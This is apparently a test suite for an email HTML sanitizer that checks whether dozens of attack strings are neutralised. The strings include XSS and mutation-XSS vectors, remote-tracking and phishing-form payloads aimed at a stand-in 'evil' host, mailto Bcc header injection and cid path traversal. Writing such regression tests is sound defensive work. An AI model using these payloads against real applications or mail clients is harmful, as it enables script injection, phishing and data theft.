/**
 * Adversarial review of the sanitizer, renderer and helpers. Each `describe`
 * mixes regression coverage for vectors that already held with tests that
 * failed before the accompanying fixes in src/ (noted inline as "fixed").
 */
import { describe, expect, it } from 'vitest';
import * as mail from '../src/index.js';

const PIXEL = mail.transparentPixel;
const html = (input: string, opts?: mail.RenderOptions) =>
  mail.sanitizeEmailHtml(input, opts).html;
const count = (haystack: string, needle: string) =>
  haystack.split(needle).length - 1;
/** Anything that could execute, navigate, submit, embed or fetch from the sender. */
const active =
  /<(?:script|iframe|object|embed|base|meta|link|form|input|button|svg|math|template|noscript|xmp|plaintext|textarea|title|frame|applet|audio|video|source|style\s)|\son[a-z]+\s*=|javascript:|vbscript:|data:text|expression\(|behavior:|-moz-binding|@import|position\s*:|srcdoc|evil/i;

describe('script and handler smuggling', () => {
  const vectors = [
    '<svg><script>alert(1)</script></svg>',
    '<math><mi xlink:href="javascript:alert(1)">x</mi></math>',
    '<a href="jAvAsCrIpT:alert(1)">x</a>',
    '<a href="&#106;avascript:alert(1)">x</a>',
    '<a href="java&Tab;script:alert(1)">x</a>',
    '<a href="&#x6A;&#x61;vascript&colon;alert(1)">x</a>',
    '<a href="\x01javascript:alert(1)">x</a>',
    '<a href=" javascript:alert(1)">x</a>',
    '<a href="data:text/html,<script>alert(1)</script>">x</a>',
    '<a href="vbscript:x">x</a><a href="blob:https://app/x">y</a><a href="file:///etc/passwd">z</a>',
    '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
    '<object data="https://evil/x.swf"></object><embed src="https://evil/x.swf">',
    '<base href="https://evil/"><a href="/x">rel</a>',
    '<meta http-equiv="refresh" content="0;url=https://evil">',
    '<meta http-equiv="Content-Security-Policy" content="img-src *; script-src *">',
    '<form action="https://evil"><input name="cc" autocomplete="cc-number"><button>go</button></form>',
    '<link rel="import" href="https://evil/x.html"><link rel="stylesheet" href="https://evil/x.css">',
    '<template><img src=x onerror=alert(1)></template>',
    '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>',
    '<p style="width:expression(alert(1));color:red">t</p>',
    '<p style="behavior:url(x.htc);-moz-binding:url(x.xml)">t</p>',
    '<style>@import url(https://evil/x.css); p{color:red}</style>',
    '<p style="background:url(javascript:alert(1))">t</p>',
    '<p style="position:fixed;top:0;left:0;width:100%;height:100%;z-index:9999">t</p>',
    '<style>a:visited{color:red} a:hover{color:blue}</style>',
    '<p ONCLICK="alert(1)" OnMouseOver="x" onclick\u212a="x" \uff4fnclick="x" data-x="1">t</p>',
    '<svg><p><style><img src=x onerror=alert(1)>',
    '<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">',
    '<![CDATA[<img src=x onerror=alert(1)>]]><svg><![CDATA[<img src=x onerror=alert(1)>]]></svg>',
    '<!--><img src=x onerror=alert(1)>--><!--[if IE]><script>alert(1)</script><![endif]-->',
    '<xmp><img src=x onerror=alert(1)></xmp><textarea><img src=x onerror=alert(1)></textarea>',
    '<title><img src=x onerror=alert(1)></title>',
    '<plaintext><img src=x onerror=alert(1)>',
    '<svg><foreignObject><div onclick="x">in</div></foreignObject></svg>',
    '<math><annotation-xml encoding="text/html"><div onclick="x">in</div></annotation-xml></math>',
    '<IMG SRC="https://evil/x" ONERROR="alert(1)" LOWSRC="https://evil/y">',
    '<a href="https://ok.example" ping="https://evil/ping" target="_top" download>x</a>',
    '<img src="x" onerror="alert(1)" srcset="javascript:alert(1) 1x">',
    '<div style="background:u\\72l(https://evil/x)">x</div>',
    '<p style="background:URL(https://evil/x)">x</p>',
  ];
  it.each(vectors.map((v, i) => [i, v]))(
    'vector %i is inert in both render modes',
    (_, payload) => {
      const inline = html(payload);
      expect(inline).not.toMatch(active);
      const doc = mail.buildEmailDocument(payload);
      expect(doc.match(/<meta\b/g)).toHaveLength(3);
      expect(doc).toContain("script-src 'none'");
      expect(doc).not.toMatch(/<script|<base|\son[a-z]+=|javascript:/i);
      expect(doc.slice(doc.indexOf('<body>'))).not.toMatch(active);
    },
  );
  it('normalizes surviving anchors and strips navigation attributes', () => {
    expect(html('<a href="https://ok.example" target="_top" ping="//x">t</a>')).toBe(
      '<div class="uh-email"><a href="https://ok.example/" target="_blank" rel="noopener noreferrer">t</a></div>',
    );
    expect(html('<a href="jAvAsCrIpT:alert(1)">x</a>')).toBe(
      '<div class="uh-email"><a>x</a></div>',
    );
  });
  it.each([
    '<style>p{font-family:"</style><img src=x onerror=alert(1)>"}</style>',
    '<style>p{font-family:"\\3c/style>\\3cimg src=x onerror=alert(1)>"}</style>',
    '<style>.a\\3c b{color:red} p\\2f x{color:red}</style>',
    '<style>p{background:url("https://cdn.example/\\7d \\3c/style>")}</style>',
    '<style>@media screen and (max-width:600px\\3c/style>){p{color:red}}</style>',
    '<style>p{color:red;}\\3c/style>\\3cimg src=x onerror=alert(1)></style>',
    '<p style="color:red;}&lt;/style&gt;&lt;img src=x onerror=alert(1)&gt;">t</p>',
  ])('stylesheet text cannot close its own element: %s', (payload) => {
    const out = html(payload, { allowedImageHosts: ['cdn.example'] });
    expect(out).not.toMatch(active);
    for (const [, css] of out.matchAll(/<style>([\s\S]*?)<\/style>/g))
      expect(css).not.toMatch(/[<>\\]/);
  });
});

describe('remote content with blockRemoteImages (default)', () => {
  const leaks: [string, string[]][] = [
    ['<img srcset="https://evil/a.png 1x, //evil/b.png 2x" src="https://evil/c.png">', ['https://evil/a.png', 'https://evil/b.png', 'https://evil/c.png']],
    ['<video poster="https://evil/p.png" src="https://evil/v.mp4"></video><audio src="https://evil/a.mp3"></audio>', []],
    ['<input type="image" src="https://evil/i.png">', []],
    ['<table background="https://evil/t.png"><tr><td background="//evil/td.png">x</td></tr></table>', ['https://evil/t.png', 'https://evil/td.png']],
    ['<html><body background="https://evil/b.png"><p>x</p></body></html>', ['https://evil/b.png']],
    ['<p style="background:url(https://evil/s.png);background-image:url(//evil/s2.png)">x</p>', ['https://evil/s.png', 'https://evil/s2.png']],
    ['<style>p{background:url(https://evil/s.png)} td{background-image:url("//evil/s2.png")}</style>', ['https://evil/s.png', 'https://evil/s2.png']],
    ['<style>@font-face{font-family:x;src:url(https://evil/f.woff)} p{font-family:x}</style>', []],
    ['<ul style="list-style-image:url(https://evil/l.png);list-style:url(https://evil/l2.png)"><li>x</li></ul>', []],
    ['<p style="cursor:url(https://evil/c.cur),auto">x</p><style>p::after{content:url(https://evil/c.png)}</style>', []],
    ['<link rel="prefetch" href="https://evil/p"><link rel="dns-prefetch" href="//evil">', []],
    ['<a href="https://ok.example" ping="https://evil/ping">x</a>', []],
    ['<object data="https://evil/o.swf"></object><embed src="https://evil/e.swf">', []],
    ['<p style="border-image:url(https://evil/b.png) 30 round;mask:url(https://evil/m.svg);-webkit-mask-image:url(https://evil/m2.svg);filter:url(https://evil/f.svg#x);clip-path:url(https://evil/c.svg#x)">x</p>', []],
    ['<p style="background:linear-gradient(red,blue),url(https://evil/g.png)">x</p>', ['https://evil/g.png']],
    ['<svg><image href="https://evil/svg.png" xlink:href="https://evil/svg2.png"/></svg>', []],
    ['<img lowsrc="https://evil/l.png" longdesc="https://evil/d" dynsrc="https://evil/x">', []],
    ['<img src="data:image/svg+xml;base64,PHN2Zy8+">', []],
    ['<picture><source srcset="https://evil/a.png"><img src="https://evil/x.png"></picture>', ['https://evil/x.png']],
    // fixed: url() inside a rejected function or a non-background property is
    // dropped before the image policy runs, so it is not reported as blocked.
    ['<p style="background:image-set(url(https://evil/i.png) 1x)">x</p>', []],
    ['<p style="color:url(https://evil/color.png)">x</p>', []],
  ];
  it.each(leaks.map((l, i) => [i, ...l] as const))(
    'payload %i leaks nothing and reports exactly the blocked URLs',
    (_, payload, blocked) => {
      const r = mail.sanitizeEmailHtml(payload);
      expect(r.html).not.toMatch(/evil/);
      expect(r.imageOrigins).toEqual([]);
      expect(r.blockedUrls).toEqual(blocked);
    },
  );
  it('fixed: drops image URLs carrying credentials even for allowed hosts', () => {
    const r = mail.sanitizeEmailHtml(
      '<img src="https://evil:pw@cdn.example/x.png"><img src="https://user@cdn.example/y.png">',
      {
        allowedImageHosts: ['cdn.example'],
        imageProxy: (u) => {
          throw new Error('proxy must not receive ' + u);
        },
      },
    );
    expect(r.html).not.toMatch(/evil|user@/);
    expect(r.imageOrigins).toEqual([]);
  });
  it('fixed: refuses host-relative image paths with dot segments from cid resolution', () => {
    const r = mail.sanitizeEmailHtml(
      '<img src="cid:..%2F..%2Fadmin%2Fdelete%3Fid%3D1"><img src="cid:%252e%252e/x"><img src="cid:a%2F..%2Fb"><img src="cid:ok@x">',
      { resolveCid: (id) => '/parts/' + id },
    );
    expect(r.html).not.toMatch(/\.\.|%2e/i);
    expect(r.html).toContain('src="/parts/ok@x"');
    expect(count(r.html, PIXEL)).toBe(3);
    const viaAttachment = mail.sanitizeEmailHtml('<img src="cid:d">', {
      attachments: [{ id: '1', messageId: 'm', filename: 'f', mimeType: 'image/png', size: 1, isInline: true, contentId: '<d>', url: '/parts/../../x' }],
    });
    expect(viaAttachment.html).toContain(PIXEL);
    expect(viaAttachment.imageOrigins).toEqual([]);
  });
  it('fixed: the CSP lists only origins of images that are actually emitted', () => {
    const polluted = mail.buildEmailDocument(
      '<p style="background:cross-fade(url(https://cdn.example/z.png),red)">x</p>',
      { allowedImageHosts: ['cdn.example'], blockRemoteImages: false },
    );
    expect(polluted).toContain('img-src data: blob: "');
    const doc = mail.buildEmailDocument(
      '<meta http-equiv="Content-Security-Policy" content="img-src *; script-src *"><base target="_top" href="https://evil/"><img src="https://cdn.example/a.png"><img src="//cdn.example/b.png"><img src="https://evil/c.png">',
      { allowedImageHosts: ['cdn.example'] },
    );
    const csp = doc.match(/http-equiv="Content-Security-Policy" content="([^"]*)"/)![1]!;
    expect(csp).toBe(
      "default-src 'none'; base-uri 'none'; form-action 'none'; script-src 'none'; style-src 'unsafe-inline'; img-src data: blob: https://cdn.example",
    );
    expect(doc.match(/<meta\b/g)).toHaveLength(3);
    expect(doc).not.toMatch(/<base|<script|evil|\son[a-z]+=/i);
  });
});

describe('scoping', () => {
  it('prefixes every selector and drops ones that cannot be scoped', () => {
    const out = html(
      '<style>html,body{margin:0} :root{--x:1} *{color:red!important} .uh-email{display:none} body *{display:none} #app{display:none} [class]{color:red} div:not(.x){color:red} div::before{content:"x"} div+p{color:red} div~p{color:red}</style><div id="app">x</div>',
    );
    const css = out.match(/<style>([\s\S]*)<\/style>/)![1]!;
    expect(css).not.toMatch(/:root|--x|\[class\]|:not|::before|\+p|~p/);
    for (const rule of css.split('}').filter(Boolean))
      for (const selector of rule.slice(0, rule.indexOf('{')).split(','))
        expect(selector).toMatch(/^\.uh-email /);
    expect(out).toContain('#email-app{display:none}');
    expect(out).toContain('<div id="email-app">');
  });
  it.each(['a"><script>', 'a b', '.x', '', '1abc', 'a,body'])(
    'rejects container class %j',
    (containerClass) => {
      expect(() => html('<p>x</p>', { containerClass })).toThrow(TypeError);
    },
  );
});

describe('fidelity fixes', () => {
  it('fixed: keeps srcset candidates whose URLs contain commas', () => {
    const r = mail.sanitizeEmailHtml(
      '<img srcset="https://cdn.example/w_300,h_200/a.png 1x, https://cdn.example/b.png 2x,https://cdn.example/c.png 3x , data:image/png;base64,AAAA 4x,https://evil/e.png 5x" src="https://cdn.example/x">',
      { allowedImageHosts: ['cdn.example'] },
    );
    expect(r.html).toContain(
      'srcset="https://cdn.example/w_300,h_200/a.png 1x, https://cdn.example/b.png 2x, https://cdn.example/c.png 3x, data:image/png;base64,AAAA 4x, ' + PIXEL + ' 5x"',
    );
    expect(r.blockedUrls).toEqual(['https://evil/e.png']);
  });
  it('fixed: keeps the <img> fallback inside <picture>', () => {
    expect(
      html('<picture><source srcset="https://evil/a.png" onload="x"><img src="https://cdn.example/x.png" alt="fallback"></picture>', { allowedImageHosts: ['cdn.example'] }),
    ).toBe('<div class="uh-email"><picture><img src="https://cdn.example/x.png" alt="fallback"></picture></div>');
  });
  it('fixed: preserves a leading blank line in <pre> across re-parsing', () => {
    expect(html('<pre>\n\nhello</pre><pre>\nonly one</pre>')).toBe(
      '<div class="uh-email"><pre>\n\nhello</pre><pre>only one</pre></div>',
    );
  });
  it('fixed: keeps the media condition of sender stylesheets', () => {
    expect(
      html('<style media="print">p{display:none}</style><style media="screen">a{color:red}</style><style media="all and (max-width:600px)">b{color:blue}</style><style media="x{}</style>">c{color:red}</style>'),
    ).toBe(
      '<div class="uh-email"><style>@media print{.uh-email p{display:none}}</style><style>.uh-email a{color:red}</style><style>@media all and (max-width:600px){.uh-email b{color:blue}}</style></div>',
    );
  });
  it('fixed: emits url() values css-tree would otherwise backslash-escape', () => {
    expect(
      html(`<p style="background:url('https://cdn.example/a(1).png');background-image:url('https://cdn.example/b c.png')">x</p>`, { allowedImageHosts: ['cdn.example'] }),
    ).toContain('style="background:url(https://cdn.example/a%281%29.png);background-image:url(https://cdn.example/b%20c.png)"');
  });
  it('parses fragments the way a browser parses a block container', () => {
    expect(html('<td>hi</td><tr><td>a</td></tr>')).toBe('<div class="uh-email">hia</div>');
    expect(html('<style>p{color:red}</style><p>x</p><style>a{color:blue}</style>')).toBe(
      '<div class="uh-email"><style>.uh-email p{color:red}</style><p>x</p><style>.uh-email a{color:blue}</style></div>',
    );
  });
});

describe('message helpers', () => {
  const message = (bodyHtml: string) =>
    ({ from: { email: 'a@b.example' }, internalDate: 0, bodyHtml }) as Parameters<typeof mail.buildReplyQuote>[0];
  it('fixed: reply quotes keep the original image URLs instead of placeholders', () => {
    const quote = mail.buildReplyQuote(message('<p>hi <img src="https://cdn.example/logo.png" onerror="x"></p>'));
    expect(quote).toContain('<img src="https://cdn.example/logo.png">');
    expect(quote).not.toMatch(/onerror/);
  });
  it('fixed: reduces unsubscribe mailto links to recipients, subject and body', () => {
    expect(mail.findUnsubscribe({ listUnsubscribe: '<mailto:leave@example.org?subject=unsub%0ABcc:victim@x.example>' })).toEqual({});
    expect(mail.findUnsubscribe({ listUnsubscribe: '<mailto:leave@example.org?bcc=evil@x.example&subject=unsubscribe%20me&cc=a@b&body=hi>' })).toEqual({
      mailto: 'mailto:leave@example.org?subject=unsubscribe%20me&body=hi',
    });
    expect(mail.findUnsubscribe({ bodyHtml: '<a href="mailto:a@b?bcc=evil@x&subject=x%0D%0ABcc:y@z">unsubscribe</a><a href="mailto:c@d?Subject=Leave&X-Header=1">unsubscribe</a>' })).toEqual({
      mailto: 'mailto:c@d?subject=Leave',
    });
  });
  it('never promotes http or non-URL unsubscribe targets to one-click', () => {
    expect(mail.findUnsubscribe({ listUnsubscribe: '<http://example.org/leave>', listUnsubscribePost: 'List-Unsubscribe=One-Click' })).toEqual({ url: 'http://example.org/leave' });
    expect(mail.findUnsubscribe({ listUnsubscribe: '<javascript:alert(1)>, <data:text/html,x>', listUnsubscribePost: 'List-Unsubscribe=One-Click' })).toEqual({});
    expect(mail.findUnsubscribe({ listUnsubscribe: 'https://a.example/1, mailto:a@x' })).toEqual({});
    expect(mail.findUnsubscribe({ listUnsubscribe: '<https://a.example/1>, <https://b.example/2>, <mailto:a@x>, <mailto:b@x>' })).toEqual({ url: 'https://a.example/1', mailto: 'mailto:a@x' });
    expect(mail.findUnsubscribe({ bodyHtml: '<a href="javascript:alert(1)">unsubscribe</a><a href="https://x.example/u">Unsubscribe</a>' })).toEqual({ url: 'https://x.example/u' });
  });
  it('quote splitting returns original markup, so both halves must be sanitized before display', () => {
    const split = mail.splitQuotedHtml('<p onclick="x">hi</p><div class="gmail_quote"><img src=x onerror=alert(1)></div>');
    expect(split.kind).toBe('gmail');
    expect(split.quoted).toContain('onerror');
    expect(mail.sanitizeInline(split.visible) + mail.sanitizeInline(split.quoted)).not.toMatch(/onclick|onerror/);
  });
  it('linkifies only http(s) and mailto and escapes everything else', () => {
    const out = mail.textToHtml(`javascript:alert(1) data:text/html,x <b>&amp; https://ok.example/?a=1&b="x' foo@bar.example.`);
    expect(out).not.toMatch(/href="(?!https:|mailto:)/);
    expect(out).toContain('&lt;b&gt;&amp;amp;');
    expect(out).toContain('href="https://ok.example/?a=1&amp;b="');
    expect(out).toContain('href="mailto:foo@bar.example"');
    expect(mail.textToHtml('a\r\nb\rc\nd')).toBe('<div style="white-space:pre-wrap">a<br>b<br>c<br>d</div>');
  });
});

describe('resource exhaustion', () => {
  const nested = (tag: string, depth: number, text = 'x') => `<${tag}>`.repeat(depth) + text;
  it('fixed: survives hostile nesting depth without overflowing the stack', () => {
    expect(() => mail.sanitizeEmailHtml('<a href="https://ok.example">' + nested('span', 8000))).not.toThrow();
    expect(mail.htmlToText(nested('span', 8000, 'deep text'))).toBe('deep text');
    expect(mail.makeSnippet(nested('span', 8000, 'deep text'))).toBe('deep text');
    const input = nested('span', 8000);
    expect(mail.splitQuotedHtml(input)).toEqual({ visible: input, quoted: '', kind: null });
    expect(() => mail.splitQuotedHtml('<p>me</p>' + '<blockquote type="cite">q'.repeat(3000))).not.toThrow();
  });
  it('fixed: handles tens of thousands of sibling nodes in linear time', () => {
    const many = '<p>x</p>'.repeat(80000);
    const started = performance.now();
    expect(mail.sanitizeEmailHtml(many).html).toContain('<p>x</p>'.repeat(80000));
    expect(mail.htmlToText(many)).toHaveLength(80000 * 3 - 2);
    expect(performance.now() - started).toBeLessThan(2500);
  });
  it('fixed: linkifies long words in linear time', () => {
    const started = performance.now();
    mail.textToHtml('a'.repeat(80000) + '\n' + 'a.'.repeat(40000));
    expect(performance.now() - started).toBeLessThan(1500);
  });
  it('fixed: splits deeply nested markup in bounded time', () => {
    const started = performance.now();
    expect(mail.splitQuotedHtml('<div>text '.repeat(3000) + '</div>'.repeat(3000)).kind).toBeNull();
    expect(performance.now() - started).toBeLessThan(1500);
  });
  it('fixed: bounds plain-text quote nesting', () => {
    const out = mail.textToHtml('>'.repeat(100000) + 'x');
    expect(out.match(/<blockquote>/g)).toHaveLength(64);
    expect(out.length).toBeLessThan(100000 * 5);
  });
  it('tolerates 10 MB stylesheets and attributes', () => {
    const started = performance.now();
    expect(html('<style>' + 'p{color:red;background:url(https://evil/x.png)}'.repeat(100000) + '</style>')).not.toMatch(/evil/);
    expect(html('<p style="' + 'color:red;'.repeat(300000) + '" class="' + 'a'.repeat(3_000_000) + '">x</p>')).toContain('color:red');
    expect(performance.now() - started).toBeLessThan(10000);
  });
});
